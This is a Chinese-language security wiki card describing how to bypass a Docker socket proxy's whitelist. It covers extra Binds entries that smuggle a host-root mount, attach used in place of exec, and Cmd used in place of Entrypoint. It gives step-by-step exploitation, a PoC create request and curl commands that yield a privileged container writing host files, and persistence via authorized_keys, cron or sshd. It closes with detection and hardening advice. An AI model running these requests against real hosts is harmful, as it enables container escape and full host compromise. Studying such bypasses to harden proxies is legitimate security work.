---
id: cloud-container-docker-socket-proxy-whitelist-bypass
title: Docker Socket 代理白名单绕过：多 Binds 夹带 /:/hostos 挂载、attach 替代 exec、Cmd 替代 Entrypoint 创建特权容器写宿主文件
type: scenario
domain: cloud
path: cloud/container
technique: docker-socket-proxy-whitelist-bypass
tags:
- docker
- container
- escape
- docker-sock
- socket-proxy
- whitelist-bypass
- bind-mount
- api
- offensi
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T03:50:20+08:00'
  notes: 已对照原文0x01.4节与图06核对：unpriv 进程→/var/run/somethingelse.sock(unpriv:root)→反向代理→/var/run/docker.sock(root:docker) 架构、Binds 数组夹带 /:/hostos 与 /dev/log:/dev/log 放行、exec 被拦改用 attach、Cmd 替代 Entrypoint 创建 Privileged 容器 touch /hostos/root/1.txt 的请求体均与原文一致；原文无成功回显，confidence medium 与说明正确。affected_versions 未设（技术类，正确）；无 sources/source_url/文章ID（offensi 为正文案例来源引述、无URL）；dedup top 非自身重复，除 docker-socket-tcp-escape 等为不同机制；dup-scan 无本篇 pair。0x01.1/0x01.2/0x01.3/runC/DirtyCow/识别脚本按既有卡覆盖跳过，经抽查 docker-socket-tcp-escape 卡已覆盖容器内挂载 docker.sock 与 nsenter 变体，认可。未验证点：未在代理环境复跑。
url: /docs/cloud/container/cloud-container-docker-socket-proxy-whitelist-bypass/
draft: false
kb_aliases:
- docker.sock 代理白名单绕过
- docker-socket-proxy 绕过
- 多 Binds 夹带挂载
- /containers/{id}/attach 绕过 exec 拦截
- Cmd 替代 Entrypoint
- Google Cloud Shell 逃逸手法
---

## 一句话结论

当宿主机把 `/var/run/docker.sock` 藏在反向代理之后（容器只暴露 `/var/run/somethingelse.sock`，代理按方法/路径/JSON 体白名单决定是否转发到 docker.sock）时，代理的白名单若只做了宽松的“命中即放行”，可被逐项绕过：挂载校验只认 `/dev/log:/dev/log` 就提交 `Binds: ["/:/hostos", "/dev/log:/dev/log"]` 夹带宿主机根目录；`/containers/{id}/exec` 被拦就改用 `/containers/{id}/attach` 交互；`Entrypoint` 被过滤就用 `Cmd` 执行命令。最终创建 `Privileged: true` 且挂载宿主机 `/` 的容器，以宿主机 root 写任意文件完成逃逸。

## 原理

- **受限代理的架构**：`/var/run/docker.sock` 仅 root/docker 组可读写，直接挂进容器等于交出宿主控制权。因此常见加固是：容器内只暴露另一个 unprivileged socket（如 `/var/run/somethingelse.sock`），反向代理把它转发到 docker.sock，并依据预置白名单（HTTP 方法、路径如 `/containers/create`、JSON 体字段）决定是否放行——原始案例见 offensi 对 Google Cloud Shell 漏洞的分析（原文引用）。
- **绕过一：多 Binds 夹带**：代理在验证挂载时只检查请求中是否出现允许的 `"/dev/log:/dev/log"`（例如逐项 `in` 判断），而不是“拒绝所有未列举的 Bind”。提交 `"Binds": ["/:/hostos", "/dev/log:/dev/log"]` 时，白名单项存在 → 放行，同时恶意挂载 `/:/hostos` 也被 docker 接受，宿主机根目录进入新容器。
- **绕过二：attach 替代 exec**：代理可能拦截 `/containers/{id}/exec` 与 `/exec/{id}/start`（命令执行）；但 `/containers/{id}/attach?logs=1&stream=1&stdin=true&stdout=true&stderr=true` 是另一条 API，用于附着到已运行容器的标准输入输出，通常不在拦截列表里。对以 shell 为 Cmd 的容器 attach 即可获得交互执行。
- **绕过三：Cmd 替代 Entrypoint**：创建容器时若 `Entrypoint` 被过滤，可用 `Cmd` 传入要执行的命令（如 `["touch", "/hostos/root/1.txt"]`），docker 会直接以该命令启动容器，不必设置 Entrypoint。
- **最终危害**：容器以 `Privileged: true` 启动且绑定宿主机 `/` 到 `/hostos`，容器内即可读写宿主机任意文件（写 `/hostos/root/.ssh/authorized_keys`、`/hostos/etc/cron.d/`、替换二进制等），等价宿主机 root。原文给出的创建请求同时带上 `Volumes`、`HostConfig.Binds` 与 `Cmd`，点击/发送后宿主文件被写入。
- **为什么成立**：这是“防御方在代理层做字段级白名单”的经典失效模式——校验逻辑假设请求里只会有白名单内的值，却没限制附加字段/数组元素；且 Docker API 有多条等价路径（exec/attach、Entrypoint/Cmd），只拦其中一条等于没拦。

## 触发条件

- 容器内可访问指向 docker.sock 的反向代理 socket（如 `/var/run/somethingelse.sock`），且代理白名单存在但实现不严（逐项放行而非全量拒绝）。
- 代理放行了 `/containers/create`、`/containers/{id}/start` 等创建/启动接口，或至少未拦截 `attach`。
- 目标 Docker daemon 允许创建 `Privileged` 容器并做任意 `Binds` 挂载（默认允许，除非守护进程配置限制）。
- 攻击者能在容器内调用该 socket（`curl --unix-socket`）并知道或猜出可用镜像（原文示例为内部镜像名）。

## 利用步骤

1. 确认代理 socket 可访问：`curl -i -s --unix-socket /var/run/somethingelse.sock http://localhost/version` 或 `/containers/json`，观察白名单拦截规律（哪些路径/字段被拒）。
2. 试探挂载白名单：创建容器时提交多个 Binds，把允许项 `/dev/log:/dev/log` 与恶意项 `/:/hostos` 放在同一数组。
3. 若 `/containers/create` 放行，则用 `Cmd` 传入落地命令、`Privileged: true`、`Binds` 含宿主机根，启动容器；若需要交互，改用 `/containers/{id}/attach?logs=1&stream=1&stdin=true&stdout=true&stderr=true` 附着到 shell。
4. 创建示例（原文）：`{"Cmd":["touch","/hostos/root/1.txt"],"Image":"<内部镜像>","Volumes":{"/hostos/":{}},"HostConfig":{"Binds":["/:/hostos","/dev/log:/dev/log"],"Privileged":true}}` 提交到 `/containers/create`，再 `/containers/{id}/start`。
5. 在容器内/通过 attach 校验宿主机文件已可写（`ls /hostos/root`、`touch /hostos/root/1.txt`），随后写 authorized_keys、crontab 或替换 sshd 等完成持久化。

## PoC

```http
# 通过受限代理 socket 创建特权容器，夹带宿主机根挂载
POST /containers/create HTTP/1.1
Host: localhost
Content-Type: application/json

{"Hostname":"","Domainname":"","User":"","AttachStdin":true,"AttachStdout":true,"AttachStderr":true,"Tty":true,"OpenStdin":true,"StdinOnce":true,"Entrypoint":"","Cmd":["touch","/hostos/root/1.txt"],"Image":"dockerint.company.com/xxx/imagename:1.0.0-SNAPSHOT","Volumes":{"/hostos/":{}},"HostConfig":{"Binds":["/:/hostos","/dev/log:/dev/log"],"Privileged":true}}
```

```bash
# 用 unix socket 发送
curl -i -s --unix-socket /var/run/somethingelse.sock -X POST \
  -H 'Content-Type: application/json' \
  --data-binary '{"Cmd":["touch","/hostos/root/1.txt"],"Image":"<image>","Volumes":{"/hostos/":{}},"HostConfig":{"Binds":["/:/hostos","/dev/log:/dev/log"],"Privileged":true}}' \
  http://localhost/containers/create

# 交互替代 exec：attach 到运行中的 shell 容器
curl -i -s --unix-socket /var/run/somethingelse.sock -X POST \
  "http://localhost/containers/<container_id>/attach?logs=1&stream=1&stdin=true&stdout=true&stderr=true"
```

说明：原文引用 offensi 对 Google Cloud Shell 两个 bug 的分析并给出上述请求；文章本身未附成功回显截图，实际效果依赖代理白名单的具体实现，confidence 标 medium。未在实验环境复跑。

## 变体与关联

- 变体：白名单若改为“只允许 `Binds` 长度 1 且值为 `/dev/log:/dev/log`”，可尝试其他等价字段（`VolumesFrom`、`Mounts`、`--device`）或换用 `/containers/{id}/update` 等接口增补挂载。
- 变体：若 `/containers/create` 被严格校验，可尝试 attach 到已有特权容器、使用 `/exec` 的替代路径或通过镜像构建（build）阶段落地。
- 关联：[[cloud-container-docker-socket-tcp-escape]]（socket/2375 直接暴露的控制链，本卡是其“代理白名单加固”被绕过的场景）；[[cloud-container-docker-privileged-host-disk-escape]]（特权容器挂盘）；[[cloud-container-docker-cgroup-release-agent-escape]]（另一类逃逸原语）。
- 边界：代理做了严格 JSON Schema 校验（拒绝未知/多余字段与数组元素）、对 `Privileged`/`Binds`/`Cmd` 全量限制、或只读挂载 socket 时，本链失效。

## 检测与防御

- **代理实现**：白名单改为“默认拒绝 + 精确匹配”（如仅允许固定的方法/路径且 JSON 字段集合完全一致、Binds 只允许指定单值），拒绝任何多余数组元素/未知字段；对 `Privileged`、`Binds`、`Cmd`、`Entrypoint` 全部纳入校验，且拦截 `attach`、`exec`、`build` 等执行类接口。
- **Docker 侧**：使用 rootless Docker 或限制 daemon 接受 `priviliged`/任意 bind（如 authorization plugin、userns-remap）；不要把未受限 socket 交给业务容器，代理进程本身低权限。
- **检测**：代理日志中出现 Binds 数组包含 `/:/hostos`、`/`、`/etc`、`/root` 等敏感源；请求含 `Attach*`、`Privileged:true`、`Cmd` 数组执行 touch/写文件命令；宿主机出现新容器且挂载了 `/`；宿主 root 目录/计划任务异常变化。
- **加固**：对 socket 代理做回归测试（尝试多值 Binds、exec/attach 互换、Entrypoint/Cmd 互换），确保所有等价 API 都被覆盖；容器运行时启用 seccomp/AppArmor 默认配置。
